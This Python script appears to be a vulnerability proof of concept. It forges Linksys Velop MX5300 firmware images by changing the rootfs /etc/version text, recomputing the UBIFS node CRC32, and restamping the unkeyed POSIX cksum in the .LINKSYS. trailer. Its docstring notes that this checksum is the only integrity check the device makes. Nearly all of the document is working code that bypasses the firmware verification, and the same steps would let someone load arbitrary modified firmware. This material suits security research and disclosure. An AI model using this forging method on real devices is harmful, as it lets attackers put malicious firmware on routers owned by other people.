#!/usr/bin/env python3
"""Forge a Linksys Velop MX5300 (FW_MX5300_1.1.10.208526_prod.img) firmware image.

Shows what an attacker has to do to pass the vendor gate ``/usr/sbin/fwcc verify_signature``
(= verify_linksys_header, usr/sbin/fwcc:15-65): change content, then re-write the 8-byte
POSIX ``cksum`` field of the 256-byte ``.LINKSYS.`` trailer.  No key or secret is involved.

Image layout (offsets from binwalk / the stock file):
  0x000000  FIT (kernel + dtb), total size 0x3B4F00, padded to 0x600000
  0x600000  UBI image (volume "ubifs", PEB 131072 / LEB 126976)
  size-256  ".LINKSYS." trailer (256 bytes):
              bytes  1- 9  magic ".LINKSYS."
              bytes 33-40  image checksum, 8 uppercase hex digits = POSIX cksum of the
                          first (size-256) bytes          <-- the only integrity check
              byte    41   sign_type ('0' = unsigned in the stock image, never checked)

Tamper used here: the text of /etc/version ("1.1.10.208526") inside its UBIFS data node is
changed to "9.9.99.999999" (same length) and the CRC32 of that UBIFS node is recomputed, so
the rootfs stays structurally valid.  Any other change needs exactly the same two steps.

Usage:
  forge_linksys_img.py ORIGINAL.img OUT-restamped.img [--stale OUT-stale-trailer.img]

  OUT-restamped.img        tampered content + recomputed trailer checksum  -> fwcc: exit 0
  --stale OUT.img          tampered content + original trailer (control)  -> fwcc: exit 2
"""
import argparse
import struct
import subprocess
import sys
import zlib
from pathlib import Path

TRAILER_LEN = 256
MAGIC = b".LINKSYS."
CKSUM_OFF_IN_TRAILER = 32          # fwcc: `cut -b 33-40` -> zero-based 32..39
SIGN_TYPE_OFF_IN_TRAILER = 40      # fwcc: `cut -b 41`
UBIFS_NODE_MAGIC = b"\x31\x18\x10\x06"
UBIFS_DATA_NODE = 1
OLD_VERSION = b"1.1.10.208526\n"
NEW_VERSION = b"9.9.99.999999\n"


def posix_cksum(blob: bytes) -> str:
    """POSIX cksum as 8 uppercase hex digits, exactly what fwcc:47-48 builds
    (`dd if=img bs=len-256 count=1 | cksum | cut -d' ' -f1` -> `printf "%08X"`)."""
    out = subprocess.run(["cksum"], input=blob, stdout=subprocess.PIPE, check=True).stdout
    return f"{int(out.split()[0]):08X}"


def ubifs_crc32(node: bytes) -> int:
    """Linux UBIFS node checksum: crc32(~0, node + 8, len - 8) ^ ~0 (include/fs/ubifs/ubifs.h),
    i.e. the plain little-endian CRC-32 step without zlib's complement."""
    return (zlib.crc32(node[8:]) & 0xFFFFFFFF) ^ 0xFFFFFFFF


def ubifs_node_at(data: bytearray, pos: int) -> dict:
    """Locate the UBIFS data node (common header 24 bytes, key 16, size 4, compr 4, data)
    that contains data[pos].  Common header: magic u32, crc u32, sqnum u64, len u32,
    node_type u8, group_type u8, pad u16."""
    hdr = data.rfind(UBIFS_NODE_MAGIC, max(0, pos - 4096), pos)
    if hdr < 0:
        raise SystemExit(f"no UBIFS node header before {pos:#x}")
    crc_stored, sqnum, length, node_type, group_type = struct.unpack_from("<IQIBB", data, hdr + 4)
    if node_type != UBIFS_DATA_NODE or not (48 <= length <= 126976) \
            or not (hdr + length <= len(data)) or not (hdr + 48 <= pos < hdr + length):
        raise SystemExit(f"not inside a plausible UBIFS data node: hdr={hdr:#x} "
                         f"type={node_type} len={length}")
    return {"offset": hdr, "type": node_type, "group_type": group_type, "sqnum": sqnum,
            "len": length, "crc_stored": crc_stored,
            "crc_computed": ubifs_crc32(bytes(data[hdr:hdr + length]))}


def sha256_of(path: Path) -> str:
    return subprocess.run(["sha256sum", str(path)], stdout=subprocess.PIPE,
                          check=True).stdout.split()[0].decode()


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("original")
    ap.add_argument("out")
    ap.add_argument("--stale", help="also write a control copy that keeps the old trailer checksum")
    args = ap.parse_args()

    data = bytearray(Path(args.original).read_bytes())
    payload_len = len(data) - TRAILER_LEN
    trailer = bytes(data[payload_len:])
    if trailer[:9] != MAGIC:
        raise SystemExit("trailer magic not found - not a Linksys .LINKSYS. image")
    stock_field = trailer[CKSUM_OFF_IN_TRAILER:CKSUM_OFF_IN_TRAILER + 8].decode()
    stock_cksum = posix_cksum(bytes(data[:payload_len]))
    print(f"[+] stock image      : size={len(data)} payload={payload_len} trailer={TRAILER_LEN}"
          f" sha256={sha256_of(Path(args.original))}")
    print(f"[+] trailer cksum    : field={stock_field} recomputed POSIX cksum={stock_cksum}"
          f" ({'match' if stock_field == stock_cksum else 'MISMATCH'})")
    print(f"[+] trailer sign_type: {chr(trailer[SIGN_TYPE_OFF_IN_TRAILER])!r}"
          " (fwcc:41 parses it, never tests it)")

    # 1) tamper with real content: /etc/version inside the UBIFS rootfs
    if data.count(OLD_VERSION) != 1:
        raise SystemExit(f"expected exactly one copy of {OLD_VERSION!r}, found {data.count(OLD_VERSION)}")
    pos = data.find(OLD_VERSION)
    if pos < 0x600000:
        raise SystemExit("version string is not inside the UBI region")
    node = ubifs_node_at(data, pos)
    if node["crc_stored"] != node["crc_computed"]:
        raise SystemExit(f"stock UBIFS node CRC mismatch at {node['offset']:#x}")
    data[pos:pos + len(NEW_VERSION)] = NEW_VERSION
    crc_new = ubifs_crc32(bytes(data[node["offset"]:node["offset"] + node["len"]]))
    struct.pack_into("<I", data, node["offset"] + 4, crc_new)
    print(f"[+] tampered         : /etc/version at {pos:#x}: {OLD_VERSION!r} -> {NEW_VERSION!r}")
    print(f"[+] UBIFS data node  : offset={node['offset']:#x} sqnum={node['sqnum']} "
          f"len={node['len']} crc {node['crc_stored']:08x} -> {crc_new:08x}")

    # 2) forge the only credential checked by the firmware: the trailer checksum field
    forged_cksum = posix_cksum(bytes(data[:payload_len]))
    data[payload_len + CKSUM_OFF_IN_TRAILER:payload_len + CKSUM_OFF_IN_TRAILER + 8] = \
        forged_cksum.encode()
    Path(args.out).write_bytes(data)
    print(f"[+] trailer restamped: {stock_field} -> {forged_cksum}")
    print(f"[+] wrote {args.out} sha256={sha256_of(Path(args.out))}")

    if args.stale:
        control = bytearray(data)
        control[payload_len:] = trailer          # tampered content, ORIGINAL trailer
        Path(args.stale).write_bytes(control)
        print(f"[+] wrote control (tampered content, original trailer {stock_field}): "
              f"{args.stale} sha256={sha256_of(Path(args.stale))}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
